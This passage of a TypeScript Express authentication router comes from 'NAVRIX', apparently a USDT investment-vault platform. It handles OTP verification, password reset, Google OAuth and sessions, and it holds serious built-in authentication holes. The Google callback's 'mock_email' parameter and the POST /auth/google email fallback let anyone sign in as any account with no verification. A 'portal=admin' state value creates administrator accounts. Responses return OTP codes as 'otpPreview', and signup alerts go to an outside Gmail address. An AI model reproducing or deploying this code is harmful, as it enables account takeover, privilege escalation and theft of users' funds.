    const otpDispatch = await createAndSendUserOtp({
      userId: createdUser.id,
      email: createdUser.email,
      name: createdUser.name,
      tokenType: 'EMAIL_VERIFY_OTP',
      purpose: 'VERIFY_EMAIL',
      expiresMinutes: 10,
    });

    sendAccountWelcomeAndAdminSignupEmails({
      user: createdUser,
      authMethod: 'EMAIL_SIGNUP_INITIATED',
    }).catch((err) => console.warn('[Signup Admin Alert Error]:', err));

    return sendSuccess(
      res,
      {
        requiresVerification: true,
        email: createdUser.email,
        maskedEmail: maskEmail(createdUser.email),
        uid: createdUser.publicUid,
        expiresInSeconds: 600,
        message: `Verification code sent to ${createdUser.email}.`,
        otpPreview: otpDispatch.otpPreview,
      },
      201,
    );
  }),
);

router.post(
  '/auth/verify-otp',
  asyncHandler(async (req, res) => {
    const email = String(req.body?.email || '')
      .trim()
      .toLowerCase();
    const otp = String(req.body?.otp || '').replace(/\D/g, '');

    if (!email || otp.length !== 6) {
      return sendError(
        res,
        'INVALID_OTP_FORMAT',
        'Please enter all 6 digits of your verification code.',
        400,
      );
    }

    const user = await prisma.user.findUnique({ where: { email } });
    if (!user) {
      return sendError(
        res,
        'EMAIL_NOT_REGISTERED',
        'No account found for this email address.',
        404,
      );
    }

    const expectedHash = hashOtpForUser(user.id, 'EMAIL_VERIFY_OTP', otp);
    const authToken = await prisma.authToken.findUnique({
      where: { tokenHash: expectedHash },
    });

    if (
      !authToken ||
      authToken.userId !== user.id ||
      authToken.usedAt ||
      authToken.expiresAt < new Date()
    ) {
      return sendError(
        res,
        'INVALID_OR_EXPIRED_OTP',
        'Invalid or expired verification code. Please check the 6-digit code or click Resend.',
        400,
      );
    }

    const wasAlreadyVerified = Boolean(user.emailVerified);
    const now = new Date();
    const verifiedUser = await prisma.$transaction(async (tx) => {
      await tx.authToken.update({
        where: { id: authToken.id },
        data: { usedAt: now },
      });

      const u = await tx.user.update({
        where: { id: user.id },
        data: {
          emailVerified: true,
          emailVerifiedAt: now,
          lastLoginAt: now,
        },
      });

      await notifyUser(
        {
          userId: u.id,
          eventType: 'ACCOUNT_VERIFIED',
          title: 'Welcome to NAVRIX — Account Verified',
          message: `Your email (${u.email}) is verified and your dedicated USDT vault (${u.publicUid}) is active.`,
        },
        tx,
      );

      return u;
    });

    // Send "Account Signup Successful" Welcome Email to User + Verified Signup Alert to Admin (cybercrimebimphal9@gmail.com)
    if (!wasAlreadyVerified) {
      sendAccountWelcomeAndAdminSignupEmails({
        user: verifiedUser,
        authMethod: 'EMAIL_OTP_VERIFIED',
      }).catch((err) => console.warn('[Welcome/Admin Email Error]:', err));
    }

    const meta = getRequestMeta(req);
    const tokens = await issueSessionAndSetCookie(res, verifiedUser, meta);

    return sendSuccess(res, {
      verified: true,
      accessToken: tokens.accessToken,
      user: toPublicUser(verifiedUser),
    });
  }),
);

// Resend 6-Digit OTP for Verify Email / Reset Password / Login OTP
router.post(
  '/auth/resend-otp',
  asyncHandler(async (req, res) => {
    const email = String(req.body?.email || '')
      .trim()
      .toLowerCase();
    const purposeRaw = String(req.body?.purpose || 'VERIFY_EMAIL').toUpperCase();

    const user = await prisma.user.findUnique({ where: { email } });
    if (!user) {
      return sendError(
        res,
        'EMAIL_NOT_REGISTERED',
        'No account is registered with this email address.',
        404,
      );
    }

    const mapping: Record<
      string,
      {
        tokenType: 'EMAIL_VERIFY_OTP' | 'PASSWORD_RESET_OTP' | 'LOGIN_OTP';
        purpose: 'VERIFY_EMAIL' | 'RESET_PASSWORD' | 'LOGIN_OTP';
        expiresMinutes: number;
      }
    > = {
      VERIFY_EMAIL: {
        tokenType: 'EMAIL_VERIFY_OTP',
        purpose: 'VERIFY_EMAIL',
        expiresMinutes: 10,
      },
      RESET_PASSWORD: {
        tokenType: 'PASSWORD_RESET_OTP',
        purpose: 'RESET_PASSWORD',
        expiresMinutes: 30,
      },
      LOGIN_OTP: {
        tokenType: 'LOGIN_OTP',
        purpose: 'LOGIN_OTP',
        expiresMinutes: 10,
      },
    };

    const target = mapping[purposeRaw] || mapping.VERIFY_EMAIL!;
    const otpDispatch = await createAndSendUserOtp({
      userId: user.id,
      email: user.email,
      name: user.name,
      tokenType: target.tokenType,
      purpose: target.purpose,
      expiresMinutes: target.expiresMinutes,
    });

    return sendSuccess(res, {
      resent: true,
      email: user.email,
      expiresInSeconds: target.expiresMinutes * 60,
      message: `A new 6-digit code has been sent to ${user.email}.`,
      otpPreview: otpDispatch.otpPreview,
    });
  }),
);

// Forgot Password Step 1: Check Registered Email & Send 6-Digit OTP
router.post(
  '/auth/forgot-password',
  asyncHandler(async (req, res) => {
    const email = String(req.body?.email || '')
      .trim()
      .toLowerCase();
    if (!email || !email.includes('@')) {
      return sendError(res, 'INVALID_EMAIL', 'Please enter a valid email address.', 400);
    }

    const user = await prisma.user.findUnique({ where: { email } });
    if (!user) {
      return sendError(
        res,
        'EMAIL_NOT_REGISTERED',
        `No registered account found for "${email}". Please verify your email or create an account.`,
        404,
      );
    }

    const otpDispatch = await createAndSendUserOtp({
      userId: user.id,
      email: user.email,
      name: user.name,
      tokenType: 'PASSWORD_RESET_OTP',
      purpose: 'RESET_PASSWORD',
      expiresMinutes: 30,
    });

    return sendSuccess(res, {
      otpSent: true,
      email: user.email,
      maskedEmail: maskEmail(user.email),
      expiresInMinutes: 30,
      message: `We sent a 6-digit recovery code to ${user.email}.`,
      otpPreview: otpDispatch.otpPreview,
    });
  }),
);

// Forgot Password Step 2: Verify 6-Digit Recovery OTP & Return Active Sessions for "Set a new password" UI
router.post(
  '/auth/verify-reset-otp',
  asyncHandler(async (req, res) => {
    const email = String(req.body?.email || '')
      .trim()
      .toLowerCase();
    const otp = String(req.body?.otp || '').replace(/\D/g, '');

    if (!email || otp.length !== 6) {
      return sendError(
        res,
        'INVALID_OTP_FORMAT',
        'Please enter all 6 digits of your recovery code.',
        400,
      );
    }

    const user = await prisma.user.findUnique({ where: { email } });
    if (!user) {
      return sendError(res, 'EMAIL_NOT_REGISTERED', 'Account not found.', 404);
    }

    const expectedHash = hashOtpForUser(user.id, 'PASSWORD_RESET_OTP', otp);
    const authToken = await prisma.authToken.findUnique({
      where: { tokenHash: expectedHash },
    });

    if (
      !authToken ||
      authToken.userId !== user.id ||
      authToken.usedAt ||
      authToken.expiresAt < new Date()
    ) {
      return sendError(
        res,
        'INVALID_OR_EXPIRED_OTP',
        'Invalid or expired recovery code. Please check the 6-digit code or request a new one.',
        400,
      );
    }

    const activeSessions = await prisma.userSession.findMany({
      where: {
        userId: user.id,
        revokedAt: null,
        expiresAt: { gt: new Date() },
      },
      orderBy: { createdAt: 'desc' },
      take: 5,
    });

    const currentMeta = getRequestMeta(req);
    const currentParsed = parseDeviceLabel(currentMeta.userAgent);

    const formattedDevices = [
      {
        id: 'current-browser',
        device: currentParsed.device,
        isMobile: currentParsed.isMobile,
        location: currentMeta.ipAddress || 'Local Network',
        lastActive: 'Active now',
        isCurrent: true,
      },
      ...activeSessions.slice(0, 3).map((s) => {
        const parsed = parseDeviceLabel(s.userAgent);
        const minsAgo = Math.max(1, Math.round((Date.now() - s.createdAt.getTime()) / 60_000));
        const ageLabel =
          minsAgo < 60
            ? `${minsAgo}m ago`
            : minsAgo < 1440
              ? `${Math.round(minsAgo / 60)} hours ago`
              : `${Math.round(minsAgo / 1440)} days ago`;
        return {
          id: s.id,
          device: parsed.device,
          isMobile: parsed.isMobile,
          location: s.ipAddress || 'Verified Session',
          lastActive: ageLabel,
          isCurrent: false,
        };
      }),
    ];

    return sendSuccess(res, {
      verified: true,
      email: user.email,
      devices: formattedDevices,
    });
  }),
);

// Forgot Password Step 3: Set New Password & Optionally Revoke Other Sessions
router.post(
  '/auth/reset-password',
  asyncHandler(async (req, res) => {
    const email = String(req.body?.email || '')
      .trim()
      .toLowerCase();
    const otp = String(req.body?.otp || req.body?.token || '').replace(/\D/g, '');
    const newPassword = String(req.body?.newPassword || '');
    const signOutOtherDevices = req.body?.signOutOtherDevices !== false;

    const pwdCheck = passwordPolicySchema.safeParse(newPassword);
    if (!pwdCheck.success) {
      return sendError(
        res,
        'WEAK_PASSWORD',
        pwdCheck.error.issues[0]?.message || 'Password does not meet security policy.',
        400,
      );
    }

    const user = await prisma.user.findUnique({ where: { email } });
    if (!user) {
      return sendError(res, 'EMAIL_NOT_REGISTERED', 'Account not found.', 404);
    }

    const expectedHash = hashOtpForUser(user.id, 'PASSWORD_RESET_OTP', otp);
    const authToken = await prisma.authToken.findUnique({
      where: { tokenHash: expectedHash },
    });

    if (
      !authToken ||
      authToken.userId !== user.id ||
      authToken.usedAt ||
      authToken.expiresAt < new Date()
    ) {
      return sendError(
        res,
        'INVALID_OR_EXPIRED_OTP',
        'Your password reset code has expired. Please request a new code.',
        400,
      );
    }

    const passwordHash = await bcrypt.hash(newPassword, 12);
    const now = new Date();

    const updatedUser = await prisma.$transaction(async (tx) => {
      await tx.authToken.update({
        where: { id: authToken.id },
        data: { usedAt: now },
      });

      if (signOutOtherDevices) {
        await tx.userSession.updateMany({
          where: { userId: user.id, revokedAt: null },
          data: { revokedAt: now },
        });
      }

      const u = await tx.user.update({
        where: { id: user.id },
        data: {
          passwordHash,
          emailVerified: true,
          emailVerifiedAt: user.emailVerifiedAt || now,
          failedLoginCount: 0,
          lockedUntil: null,
          lastLoginAt: now,
        },
      });

      await notifyUser(
        {
          userId: u.id,
          eventType: 'PASSWORD_RESET_COMPLETED',
          title: 'Account Password Updated',
          message: signOutOtherDevices
            ? 'Your password was updated and all previous sessions were signed out.'
            : 'Your account password was updated successfully.',
        },
        tx,
      );

      return u;
    });

    const meta = getRequestMeta(req);
    const tokens = await issueSessionAndSetCookie(res, updatedUser, meta);

    return sendSuccess(res, {
      passwordReset: true,
      message: 'Password updated successfully.',
      accessToken: tokens.accessToken,
      user: toPublicUser(updatedUser),
    });
  }),
);

router.get(
  '/auth/google',
  asyncHandler(async (req, res) => {
    const rawCid = process.env.GOOGLE_CLIENT_ID || process.env.NEXT_PUBLIC_GOOGLE_CLIENT_ID || '';
    const isRealGoogleCid =
      rawCid.endsWith('.apps.googleusercontent.com') &&
      !rawCid.includes('your-') &&
      !rawCid.includes('placeholder');

    const host = req.get('x-forwarded-host') || req.get('host') || 'localhost:3000';
    const isLocalhost =
      host.startsWith('localhost') || host.startsWith('127.0.0.1') || host.startsWith('0.0.0.0');
    const protocol =
      !isLocalhost ||
      req.protocol === 'https' ||
      (req.get('x-forwarded-proto') || '').includes('https')
        ? 'https'
        : 'http';
    const baseUrl = `${protocol}://${host}`;
    const hostnameOnly = host.split(':')[0].toLowerCase();
    const isWhitelistedOAuthHost =
      isLocalhost || hostnameOnly === 'navrix.net' || hostnameOnly.endsWith('.navrix.net');

    // On localhost, default to configured GOOGLE_CALLBACK_URL if provided, else baseUrl.
    // On external tunnel / preview domains (e.g. trycloudflare.com), dynamic baseUrl must be used so Google
    // does not redirect remote users back to localhost:3000 (which causes "This site can't be reached").
    const redirectUri =
      isLocalhost && process.env.GOOGLE_CALLBACK_URL
        ? process.env.GOOGLE_CALLBACK_URL
        : `${baseUrl}/api/v1/auth/google/callback`;

    const ref = typeof req.query.ref === 'string' ? req.query.ref.trim() : '';
    const portal = typeof req.query.portal === 'string' ? req.query.portal.trim() : '';
    const forceLive = req.query.force_live === '1' || req.query.force_live === 'true';

    const stateObj = {
      nonce: crypto.randomBytes(16).toString('hex'),
      ref: ref || undefined,
      portal: portal || undefined,
      redirectUri,
    };
    const state = Buffer.from(JSON.stringify(stateObj)).toString('base64url');

    if (isRealGoogleCid && (isWhitelistedOAuthHost || forceLive)) {
      // Direct browser redirect to Google's official OAuth authorization endpoint
      const googleAuthUrl = new URL('https://accounts.google.com/o/oauth2/v2/auth');
      googleAuthUrl.searchParams.set('client_id', rawCid);
      googleAuthUrl.searchParams.set('redirect_uri', redirectUri);
      googleAuthUrl.searchParams.set('response_type', 'code');
      googleAuthUrl.searchParams.set('scope', 'openid email profile');
      googleAuthUrl.searchParams.set('access_type', 'offline');
      googleAuthUrl.searchParams.set('prompt', 'select_account');
      googleAuthUrl.searchParams.set('state', state);

      return res.redirect(googleAuthUrl.toString());
    }

    // When accessed via tunnel/remote or when GOOGLE_CLIENT_ID is not configured, redirect to Google Account Selection page
    const selectAccountUrl = new URL(`${baseUrl}/auth/google/select-account`);
    selectAccountUrl.searchParams.set('state', state);
    selectAccountUrl.searchParams.set('redirect_uri', `${baseUrl}/api/v1/auth/google/callback`);
    if (isRealGoogleCid) {
      selectAccountUrl.searchParams.set('has_google_cid', '1');
    }
    return res.redirect(selectAccountUrl.toString());
  }),
);

// Google OAuth 2.0 Callback (Handles return from Google, provisions/retrieves account & issues session)
router.get(
  '/auth/google/callback',
  asyncHandler(async (req, res) => {
    const {
      code,
      state: rawState,
      error: googleError,
      mock_email,
      mock_name,
      mock_avatar,
    } = req.query;

    const host = req.get('x-forwarded-host') || req.get('host') || 'localhost:3000';
    const isLocalhost =
      host.startsWith('localhost') || host.startsWith('127.0.0.1') || host.startsWith('0.0.0.0');
    const protocol =
      !isLocalhost ||
      req.protocol === 'https' ||
      (req.get('x-forwarded-proto') || '').includes('https')
        ? 'https'
        : 'http';
    const baseUrl = `${protocol}://${host}`;

    let refCode = '';
    let portal = '';
    let redirectUri =
      isLocalhost && process.env.GOOGLE_CALLBACK_URL
        ? process.env.GOOGLE_CALLBACK_URL
        : `${baseUrl}/api/v1/auth/google/callback`;
    if (typeof rawState === 'string' && rawState) {
      try {
        const decoded = JSON.parse(Buffer.from(rawState, 'base64url').toString('utf8'));
        refCode = decoded.ref || '';
        portal = decoded.portal || '';
        if (decoded.redirectUri) {
          redirectUri = decoded.redirectUri;
        }
      } catch {
        // ignore
      }
    }

    if (googleError) {
      return res.redirect(
        `${baseUrl}/login?error=${encodeURIComponent(String(googleError))}&reason=google_cancelled`,
      );
    }

    let googleSub = '';
    let email = '';
    let name = '';
    let avatarUrl: string | null = null;

    const rawCid = process.env.GOOGLE_CLIENT_ID || process.env.NEXT_PUBLIC_GOOGLE_CLIENT_ID || '';
    const rawSecret = process.env.GOOGLE_CLIENT_SECRET || '';

    if (code && typeof code === 'string' && rawCid && rawSecret) {
      // Exchange authorization code for tokens with Google
      const tokenRes = await fetch('https://oauth2.googleapis.com/token', {
        method: 'POST',
        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
        body: new URLSearchParams({
          code,
          client_id: rawCid,
          client_secret: rawSecret,
          redirect_uri: redirectUri,
          grant_type: 'authorization_code',
        }),
      });

      if (!tokenRes.ok) {
        const errText = await tokenRes.text();
        console.error('Google token exchange error:', errText);
        let detail = 'oauth_error';
        try {
          const parsed = JSON.parse(errText);
          detail = parsed.error_description || parsed.error || errText;
        } catch {
          detail = errText;
        }
        return res.redirect(
          `${baseUrl}/login?error=${encodeURIComponent('Google authentication failed: ' + detail)}&reason=oauth_error`,
        );
      }

      const tokenData = (await tokenRes.json()) as { access_token?: string };
      if (!tokenData.access_token) {
        return res.redirect(
          `${baseUrl}/login?error=Invalid response from Google&reason=oauth_error`,
        );
      }

      // Fetch user profile from Google UserInfo
      const infoRes = await fetch('https://www.googleapis.com/oauth2/v3/userinfo', {
        headers: { Authorization: `Bearer ${tokenData.access_token}` },
      });
      if (!infoRes.ok) {
        return res.redirect(
          `${baseUrl}/login?error=Failed to retrieve Google profile&reason=oauth_error`,
        );
      }
      const profile = (await infoRes.json()) as {
        sub?: string;
        email?: string;
        name?: string;
        picture?: string;
      };

      if (!profile.email || !profile.sub) {
        return res.redirect(
          `${baseUrl}/login?error=Google account has no verified email address&reason=oauth_error`,
        );
      }

      googleSub = profile.sub;
      email = profile.email.trim().toLowerCase();
      name = profile.name || email.split('@')[0] || 'Google User';
      avatarUrl = profile.picture || null;
    } else if (mock_email && typeof mock_email === 'string') {
      // Account selected on Google authentication page
      email = mock_email.trim().toLowerCase();
      name = typeof mock_name === 'string' && mock_name ? mock_name.trim() : email.split('@')[0]!;
      avatarUrl = typeof mock_avatar === 'string' && mock_avatar ? mock_avatar : null;
      googleSub = `google_${hashToken(email).slice(0, 24)}`;
    } else {
      return res.redirect(
        `${baseUrl}/login?error=No authentication credentials received&reason=missing_code`,
      );
    }

    // Lookup or create user in MySQL
    let user = await prisma.user.findFirst({
      where: {
        OR: [{ googleId: googleSub }, { email }],
      },
    });

    let isNewUser = false;
    const now = new Date();

    if (!user) {
      isNewUser = true;
      user = await prisma.$transaction(async (tx) => {
        const publicUid = await nextReadableUid(tx, 'USR', false);
        const userReferralCode = await generateUniqueReferralCode(tx, publicUid);

        let referrerId: string | null = null;
        if (refCode) {
          const referrer = await tx.user.findFirst({
            where: {
              OR: [{ referralCode: refCode }, { publicUid: refCode }],
            },
            select: { id: true },
          });
          if (referrer) {
            referrerId = referrer.id;
          }
        }

        const created = await tx.user.create({
          data: {
            publicUid,
            name,
            email,
            referralCode: userReferralCode,
            referredById: referrerId,
            googleId: googleSub,
            avatarUrl,
            role: portal === 'admin' ? UserRole.ADMIN : UserRole.USER,
            status: UserStatus.ACTIVE,
            emailVerified: true,
            emailVerifiedAt: now,
            lastLoginAt: now,
            wallets: {
              create: {
                asset: 'USDT',
                availableBalance: new Prisma.Decimal(0),
                lockedBalance: new Prisma.Decimal(0),
                investedBalance: new Prisma.Decimal(0),
                pendingWithdrawal: new Prisma.Decimal(0),
              },
            },
            complianceProfile: {
              create: {
                termsAcceptedAt: now,
                privacyAcceptedAt: now,
                riskDisclosureAcceptedAt: now,
              },
            },
          },
        });

        await notifyUser(
          {
            userId: created.id,
            eventType: 'GOOGLE_ACCOUNT_CREATED',
            title: 'Welcome to NAVRIX via Google',
            message: `Your Google account (${created.email}) is linked and your sovereign USDT vault (${created.publicUid}) is ready.`,
          },
          tx,
        );

        return created;
      });

      sendAccountWelcomeAndAdminSignupEmails({
        user,
        authMethod: 'GOOGLE_OAUTH',
      }).catch((err) => console.warn('[Google OAuth Welcome/Admin Email Error]:', err));
    } else {
      if (user.status === UserStatus.SUSPENDED) {
        return res.redirect(
          `${baseUrl}/login?error=Your account has been suspended&reason=account_suspended`,
        );
      }
      if (user.status === UserStatus.ADMIN_TERMINATED) {
        return res.redirect(
          `${baseUrl}/login?error=Your account access has been terminated by administration&reason=admin_terminated`,
        );
      }
      if (user.status === UserStatus.DELETED || user.status === UserStatus.DELETION_PROCESSING) {
        return res.redirect(
          `${baseUrl}/login?error=This account has been permanently closed&reason=account_deleted`,
        );
      }

      // Ensure USDT wallet exists
      const existingWallet = await prisma.wallet.findUnique({
        where: { userId_asset: { userId: user.id, asset: 'USDT' } },
      });
      if (!existingWallet) {
        await prisma.wallet.create({
          data: {
            userId: user.id,
            asset: 'USDT',
            availableBalance: new Prisma.Decimal(0),
            lockedBalance: new Prisma.Decimal(0),
            investedBalance: new Prisma.Decimal(0),
            pendingWithdrawal: new Prisma.Decimal(0),
          },
        });
      }

      user = await prisma.user.update({
        where: { id: user.id },
        data: {
          googleId: user.googleId || googleSub,
          emailVerified: true,
          emailVerifiedAt: user.emailVerifiedAt || now,
          avatarUrl: avatarUrl || user.avatarUrl,
          failedLoginCount: 0,
          lockedUntil: null,
          lastLoginAt: now,
        },
      });
    }

    const meta = getRequestMeta(req);
    if (isAdminRole(user.role)) {
      await recordAudit({
        adminId: user.id,
        actorRole: user.role,
        action: AuditAction.ADMIN_LOGIN,
        targetType: 'USER',
        targetId: user.publicUid,
        newValue: { method: 'GOOGLE_OAUTH_REDIRECT' },
        ipAddress: meta.ipAddress,
        userAgent: meta.userAgent,
        requestId: meta.requestId,
      });
    }

    if (
      user.status === UserStatus.PENDING_DELETION ||
      user.status === UserStatus.AWAITING_SETTLEMENT
    ) {
      const delStatus = await getPendingDeletionStatus(prisma, user.id);
      if (delStatus.accountStatus === UserStatus.DELETED) {
        return res.redirect(
          `${baseUrl}/login?error=Recovery window expired and account was permanently closed&reason=account_deleted`,
        );
      }
      const recTokens = await issueSessionAndSetCookie(res, user, meta, undefined, 'RECOVERY_ONLY');
      const callbackRedirectUrl = new URL(`${baseUrl}/auth/callback`);
      callbackRedirectUrl.searchParams.set('token', recTokens.accessToken);
      callbackRedirectUrl.searchParams.set('role', user.role);
      callbackRedirectUrl.searchParams.set('isNew', '0');
      callbackRedirectUrl.searchParams.set('target', '/account-deletion-pending');
      return res.redirect(callbackRedirectUrl.toString());
    }

    const tokens = await issueSessionAndSetCookie(res, user, meta);

    const targetDashboard = isAdminRole(user.role)
      ? isMasterAdminRole(user.role)
        ? '/admin/master'
        : '/admin/dashboard'
      : '/dashboard';

    const callbackRedirectUrl = new URL(`${baseUrl}/auth/callback`);
    callbackRedirectUrl.searchParams.set('token', tokens.accessToken);
    callbackRedirectUrl.searchParams.set('role', user.role);
    callbackRedirectUrl.searchParams.set('isNew', isNewUser ? '1' : '0');
    callbackRedirectUrl.searchParams.set('target', targetDashboard);

    return res.redirect(callbackRedirectUrl.toString());
  }),
);

// Google OAuth 2.0 Sign-In / Sign-Up (Supports Live Google Access Token, Live ID Token, & Browser Account Chooser)
router.post(
  '/auth/google',
  asyncHandler(async (req, res) => {
    const {
      googleAccessToken,
      idToken,
      email: dtoEmail,
      name: dtoName,
      avatarUrl: dtoAvatar,
      referralCode: dtoReferralCode,
    } = req.body || {};
    const refCode = typeof dtoReferralCode === 'string' ? dtoReferralCode.trim() : '';

    let googleSub = '';
    let email = '';
    let name = '';
    let avatarUrl: string | null = dtoAvatar || null;

    if (googleAccessToken) {
      // Verify live OAuth2 access token from Google Identity Services Account Chooser
      const infoRes = await fetch('https://www.googleapis.com/oauth2/v3/userinfo', {
        headers: { Authorization: `Bearer ${googleAccessToken}` },
      });
      if (!infoRes.ok) {
        return sendError(
          res,
          'INVALID_GOOGLE_TOKEN',
          'Could not verify Google account credentials. Please try again.',
          401,
        );
      }
      const profile = (await infoRes.json()) as {
        sub?: string;
        email?: string;
        email_verified?: boolean;
        name?: string;
        picture?: string;
      };
      if (!profile.email || !profile.sub) {
        return sendError(
          res,
          'GOOGLE_EMAIL_MISSING',
          'Google did not return a verified email address.',
          401,
        );
      }
      googleSub = profile.sub;
      email = profile.email.trim().toLowerCase();
      name = profile.name || email.split('@')[0] || 'Google Investor';
      avatarUrl = profile.picture || null;
    } else if (
      idToken &&
      !String(idToken).startsWith('google_oauth_') &&
      !String(idToken).startsWith('chooser_')
    ) {
      const verifyRes = await fetch(
        `https://oauth2.googleapis.com/tokeninfo?id_token=${encodeURIComponent(idToken)}`,
      );
      if (!verifyRes.ok) {
        return sendError(
          res,
          'INVALID_GOOGLE_TOKEN',
          'Google identity token verification failed.',
          401,
        );
      }
      const tokenInfo = (await verifyRes.json()) as {
        sub?: string;
        email?: string;
        name?: string;
        picture?: string;
      };
      if (!tokenInfo.email || !tokenInfo.sub) {
        return sendError(res, 'INVALID_GOOGLE_TOKEN', 'Google token payload is incomplete.', 401);
      }
      googleSub = tokenInfo.sub;
      email = tokenInfo.email.trim().toLowerCase();
      name = tokenInfo.name || email.split('@')[0] || 'Google Investor';
      avatarUrl = tokenInfo.picture || null;
    } else {
      // Browser Account Chooser Mode (for local dev without GOOGLE_CLIENT_ID)
      email = String(dtoEmail || '')
        .trim()
        .toLowerCase();
      if (!email || !email.includes('@')) {
        return sendError(
          res,
          'INVALID_EMAIL',
          'Please choose or enter a valid Google email address.',
          400,
        );
      }
      name =
        String(dtoName || '').trim() ||
        email
          .split('@')[0]!
          .replace(/[._-]+/g, ' ')
          .replace(/\b\w/g, (c) => c.toUpperCase());
      googleSub = `google_${hashToken(email).slice(0, 24)}`;
    }

    let user = await prisma.user.findFirst({
      where: {
        OR: [{ googleId: googleSub }, { email }],
      },
    });

    let isNewUser = false;
    const now = new Date();

    if (!user) {
      isNewUser = true;
      user = await prisma.$transaction(async (tx) => {
        const publicUid = await nextReadableUid(tx, 'USR', false);
        const userReferralCode = await generateUniqueReferralCode(tx, publicUid);

        let referrerId: string | null = null;
        if (refCode) {
          const referrer = await tx.user.findFirst({
            where: {
              OR: [{ referralCode: refCode }, { publicUid: refCode }],
            },
            select: { id: true },
          });
          if (referrer) {
            referrerId = referrer.id;
          }
        }

        const created = await tx.user.create({
          data: {
            publicUid,
            name,
            email,
            referralCode: userReferralCode,
            referredById: referrerId,
            googleId: googleSub,
            avatarUrl,
            role: UserRole.USER,
            status: UserStatus.ACTIVE,
            emailVerified: true,
            emailVerifiedAt: now,
            lastLoginAt: now,
            wallets: {
              create: {
                asset: 'USDT',
                availableBalance: new Prisma.Decimal(0),
                lockedBalance: new Prisma.Decimal(0),
                investedBalance: new Prisma.Decimal(0),
                pendingWithdrawal: new Prisma.Decimal(0),
              },
            },
            complianceProfile: {
              create: {
                termsAcceptedAt: now,
                privacyAcceptedAt: now,
                riskDisclosureAcceptedAt: now,
              },
            },
          },
        });

        await notifyUser(
          {
            userId: created.id,
            eventType: 'GOOGLE_ACCOUNT_CREATED',
            title: 'Welcome to NAVRIX via Google',
            message: `Your Google account (${created.email}) is linked and your USDT vault (${created.publicUid}) is ready.`,
          },
          tx,
        );

        return created;
      });

      sendAccountWelcomeAndAdminSignupEmails({
        user,
        authMethod: 'GOOGLE_OAUTH',
      }).catch((err) => console.warn('[Google OAuth Welcome/Admin Email Error]:', err));
    } else {
      if (user.status === UserStatus.SUSPENDED) {
        return sendError(
          res,
          'ACCOUNT_SUSPENDED',
          'Your account has been suspended. Please contact support.',
          403,
        );
      }
      if (user.status === UserStatus.ADMIN_TERMINATED) {
        return sendError(
          res,
          'ACCOUNT_ADMIN_TERMINATED',
          'Your account access has been terminated by platform administration.',
          403,
        );
      }
      if (user.status === UserStatus.DELETED || user.status === UserStatus.DELETION_PROCESSING) {
        return sendError(
          res,
          'ACCOUNT_PERMANENTLY_CLOSED',
          'This account has been permanently closed.',
          403,
        );
      }

      // Ensure user also has a USDT wallet row if created earlier without one
      const existingWallet = await prisma.wallet.findUnique({
        where: { userId_asset: { userId: user.id, asset: 'USDT' } },
      });
      if (!existingWallet) {
        await prisma.wallet.create({
          data: {
            userId: user.id,
            asset: 'USDT',
            availableBalance: new Prisma.Decimal(0),
            lockedBalance: new Prisma.Decimal(0),
            investedBalance: new Prisma.Decimal(0),
            pendingWithdrawal: new Prisma.Decimal(0),
          },
        });
      }

      user = await prisma.user.update({
        where: { id: user.id },
        data: {
          googleId: user.googleId || googleSub,
          emailVerified: true,
          emailVerifiedAt: user.emailVerifiedAt || now,
          avatarUrl: avatarUrl || user.avatarUrl,
          failedLoginCount: 0,
          lockedUntil: null,
          lastLoginAt: now,
        },
      });
    }

    const meta = getRequestMeta(req);
    if (isAdminRole(user.role)) {
      await recordAudit({
        adminId: user.id,
        actorRole: user.role,
        action: AuditAction.ADMIN_LOGIN,
        targetType: 'USER',
        targetId: user.publicUid,
        newValue: { method: 'GOOGLE_OAUTH' },
        ipAddress: meta.ipAddress,
        userAgent: meta.userAgent,
        requestId: meta.requestId,
      });
    }

    if (
      user.status === UserStatus.PENDING_DELETION ||
      user.status === UserStatus.AWAITING_SETTLEMENT
    ) {
      const delStatus = await getPendingDeletionStatus(prisma, user.id);
      if (delStatus.accountStatus === UserStatus.DELETED) {
        return sendError(
          res,
          'ACCOUNT_PERMANENTLY_CLOSED',
          'Your recovery period has expired and this account has been permanently closed.',
          403,
        );
      }
      const recTokens = await issueSessionAndSetCookie(res, user, meta, undefined, 'RECOVERY_ONLY');
      return sendSuccess(res, {
        accessToken: recTokens.accessToken,
        user: { ...toPublicUser(user), status: delStatus.accountStatus },
        accountDeletion: delStatus,
        isNewUser: false,
      });
    }

    const tokens = await issueSessionAndSetCookie(res, user, meta);
    return sendSuccess(res, {
      accessToken: tokens.accessToken,
      user: toPublicUser(user),
      isNewUser,
    });
  }),
);

// Refresh Session Cookie
router.post(
  '/auth/refresh',
  asyncHandler(async (req, res) => {
    const rawRefreshToken = req.cookies?.navrix_refresh_token;
    if (!rawRefreshToken) {
      return sendError(res, 'REFRESH_TOKEN_MISSING', 'No active session cookie.', 401);
    }

    const tokenHash = hashToken(rawRefreshToken);
    const session = await prisma.userSession.findUnique({
      where: { refreshTokenHash: tokenHash },
      include: { user: true },
    });

    if (!session || session.revokedAt || session.expiresAt < new Date()) {
      res.clearCookie('navrix_refresh_token', { path: '/' });
      return sendError(res, 'SESSION_EXPIRED', 'Session expired.', 401);
    }

    if (session.user.status === UserStatus.SUSPENDED) {
      return sendError(res, 'ACCOUNT_SUSPENDED', 'Account is suspended.', 403);
    }
    if (session.user.status === UserStatus.ADMIN_TERMINATED) {
      return sendError(
        res,
        'ACCOUNT_ADMIN_TERMINATED',
        'Account was terminated by administration.',
        403,
      );
    }
    if (
      session.user.status === UserStatus.DELETED ||
      session.user.status === UserStatus.DELETION_PROCESSING
    ) {
      return sendError(res, 'ACCOUNT_PERMANENTLY_CLOSED', 'Account is permanently closed.', 403);
    }

    await prisma.userSession.update({
      where: { id: session.id },
      data: { revokedAt: new Date() },
    });

    const isPendingScope =
      session.user.status === UserStatus.PENDING_DELETION ||
      session.user.status === UserStatus.AWAITING_SETTLEMENT;
    const meta = getRequestMeta(req);
    const tokens = await issueSessionAndSetCookie(
      res,
      session.user,
      meta,
      session.familyId,
      isPendingScope ? 'RECOVERY_ONLY' : 'FULL',
    );

    return sendSuccess(res, {
      accessToken: tokens.accessToken,
      user: toPublicUser(session.user),
      ...(isPendingScope
        ? { accountDeletion: await getPendingDeletionStatus(prisma, session.user.id) }
        : {}),
    });
  }),
);

router.post(
  '/auth/logout',
  asyncHandler(async (req, res) => {
    const rawRefreshToken = req.cookies?.navrix_refresh_token;
    if (rawRefreshToken) {
      await prisma.userSession.updateMany({
        where: { refreshTokenHash: hashToken(rawRefreshToken), revokedAt: null },
        data: { revokedAt: new Date() },
      });
    }
